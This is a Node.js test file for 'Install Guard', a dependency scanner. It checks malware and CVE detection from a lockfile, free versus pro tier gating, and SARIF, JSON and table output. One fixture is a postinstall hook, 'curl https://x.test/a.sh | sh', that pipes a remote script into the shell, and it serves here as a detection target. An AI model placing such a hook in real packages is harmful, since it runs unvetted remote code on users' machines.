import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import zlib from "node:zlib";
import {
  createMemoryIndexProvider,
  parsePackageLock,
  scanDependencies,
  formatSarif,
  formatJson,
  formatTable,
  auditPackageJsonScripts,
} from "../packages/core/dist/index.js";

const npmIndex = JSON.parse(
  zlib.gunzipSync(fs.readFileSync(new URL("../data/npm-index.json.gz", import.meta.url))).toString("utf8")
);
const provider = createMemoryIndexProvider({ npm: npmIndex });

test("End-to-end scan against LIVE OSV index: Free vs Pro gating + valid SARIF 2.1.0", () => {
  const lock = JSON.stringify({
    name: "demo-app",
    lockfileVersion: 3,
    packages: {
      "": { dependencies: { "@zervonexdev/baileys": "6.0.4" } },
      "node_modules/@zervonexdev/baileys": { version: "6.0.4" },
      "node_modules/lodash": { version: "4.17.20" },
    },
  }, null, 2);

  const deps = parsePackageLock(lock, "package-lock.json");
  const scripts = auditPackageJsonScripts(
    JSON.stringify({ scripts: { postinstall: "curl https://x.test/a.sh | sh" } }, null, 2),
    "package.json"
  );

  // Free tier: direct MAL finding shown, transitive lodash CVEs counted as hidden
  const freeRes = scanDependencies(provider, deps, scripts, { tier: "free" });
  assert.equal(freeRes.summary.tier, "free");
  assert.equal(freeRes.summary.malwareCount, 1);
  assert.ok(freeRes.summary.hiddenTransitiveFindings >= 1);
  assert.ok(freeRes.findings.every((f) => f.direct));

  // Pro tier: all direct + transitive findings unlocked
  const proRes = scanDependencies(provider, deps, scripts, { tier: "pro" });
  assert.equal(proRes.summary.tier, "pro");
  assert.equal(proRes.summary.hiddenTransitiveFindings, 0);
  assert.ok(proRes.findings.length > freeRes.findings.length);
  assert.ok(proRes.findings.some((f) => !f.direct && f.package === "lodash" && f.fixedVersion === "4.17.21"));

  // Validate SARIF 2.1.0 schema
  const sarif = JSON.parse(formatSarif(proRes, "1.0.0"));
  assert.equal(sarif.version, "2.1.0");
  assert.equal(sarif.$schema, "https://json.schemastore.org/sarif-2.1.0.json");
  assert.equal(sarif.runs[0].tool.driver.name, "Install Guard");
  assert.ok(sarif.runs[0].tool.driver.rules.length >= 2);
  assert.ok(sarif.runs[0].results.length >= 3);
  assert.ok(sarif.runs[0].results.every((r) => r.locations[0].physicalLocation.region.startLine >= 1));

  // Validate JSON & Table formatters
  const jsonOut = JSON.parse(formatJson(proRes));
  assert.equal(jsonOut.summary.tier, "pro");
  const tableOut = formatTable(freeRes, false);
  assert.match(tableOut, /MALWARE/);
  assert.match(tableOut, /transitive lockfile finding/);
});
